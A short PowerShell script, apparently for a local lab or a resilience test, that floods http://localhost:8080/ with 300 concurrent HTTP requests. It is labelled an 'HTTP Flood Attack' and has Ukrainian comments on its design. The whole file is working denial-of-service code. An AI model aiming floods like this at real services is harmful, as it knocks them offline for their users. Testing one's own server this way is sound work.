Write-Host "Starting HTTP Flood Attack..." -ForegroundColor Red
Write-Host "Press Ctrl+C to stop." -ForegroundColor Yellow

$url = "http://localhost:8080/"

# Використовуємо .NET HttpClient для високої продуктивності замість Start-Job,
# щоб не перевантажувати комп'ютер створенням 300 процесів PowerShell.
$client = New-Object System.Net.Http.HttpClient
$client.Timeout = [System.TimeSpan]::FromSeconds(5)

$tasks = @()

try {
    Write-Host "Sending 300 concurrent requests..." -ForegroundColor Red
    
    1..300 | ForEach-Object {
        $tasks += $client.GetAsync($url)
    }

    Write-Host "300 requests sent! Waiting for responses..." -ForegroundColor Yellow
    
    # Чекаємо на завершення (на вразливому сервері це займе багато часу або будуть таймаути)
    [System.Threading.Tasks.Task]::WaitAll($tasks)
    
} catch {
    # Ігноруємо помилки таймаутів
} finally {
    $client.Dispose()
    Write-Host "Attack finished." -ForegroundColor Green
}
